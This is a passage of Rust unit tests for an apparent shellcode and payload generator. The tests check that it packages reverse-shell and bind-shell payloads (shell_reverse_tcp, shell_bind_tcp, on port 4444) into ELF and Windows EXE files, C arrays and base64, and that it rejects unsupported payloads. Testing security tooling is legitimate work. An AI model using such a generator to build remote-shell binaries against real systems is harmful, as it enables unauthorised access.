        assert_eq!(&out[..4], b"\x7fELF");
        assert_eq!(out.len(), 120 + 74);
        assert_eq!(u64::from_le_bytes(out[0x60..0x68].try_into().unwrap()), 194);
        assert_eq!(u64::from_le_bytes(out[0x68..0x70].try_into().unwrap()), 194);
        assert_eq!(u64::from_le_bytes(out[0x18..0x20].try_into().unwrap()), 0x400078);

        let out = match build("linux/x86/shell_bind_tcp", "127.0.0.1", 4444, Some("elf")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
        assert_eq!(out.len(), 84 + 78);
        assert_eq!(u32::from_le_bytes(out[0x44..0x48].try_into().unwrap()), 162);
        assert_eq!(u32::from_le_bytes(out[0x48..0x4c].try_into().unwrap()), 162);
        assert_eq!(u32::from_le_bytes(out[0x18..0x1c].try_into().unwrap()), 0x08048054);
    }

    #[test]
    fn exe_format_embeds_shellcode() {
        let sc = shellcode("windows/x64/shell_reverse_tcp", "10.0.0.5", 4444).unwrap();
        let out = match build("windows/x64/shell_reverse_tcp", "10.0.0.5", 4444, Some("exe")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
        assert_eq!(&out[..2], b"MZ");
        assert_eq!(out.len(), STUB_X64.len());
        let pos = out.windows(2).position(|w| w == [0xfc, 0x48]).unwrap();
        assert_eq!(&out[pos..pos + sc.len()], &sc[..]);
        assert!(!out.windows(STUB_MARKER.len()).any(|w| w == STUB_MARKER));
    }

    #[test]
    fn text_formats_and_errors() {
        let out = build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("c")).unwrap();
        match out {
            Output::Text(t) => assert!(t.starts_with("unsigned char buf[] =") && t.contains("\\x6a\\x29")),
            _ => panic!("text expected"),
        }
        let out = build("windows/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("base64")).unwrap();
        match out {
            Output::Text(t) => assert!(!t.is_empty() && !t.contains('\n')),
            _ => panic!("text expected"),
        }
        let err = build("windows/x64/meterpreter_reverse_tcp", "127.0.0.1", 4444, None)
            .err()
            .unwrap()
            .to_string();
        assert!(err.contains("unsupported payload") && err.contains("meterpreter"));
        assert!(build("linux/x64/shell_reverse_tcp", "example.com", 4444, None).is_err());
        assert!(build("linux/x64/shell_reverse_tcp", "127.0.0.1", 0, None).is_err());
        assert!(build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("nope")).is_err());
        assert!(build("windows/shell_reverse_tcp", "127.0.0.1", 4444, Some("exe")).is_err());
        assert!(build("windows/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("elf")).is_err());
        assert!(build("linux/armle/shell_reverse_tcp", "127.0.0.1", 4444, Some("elf")).is_err());
    }
}
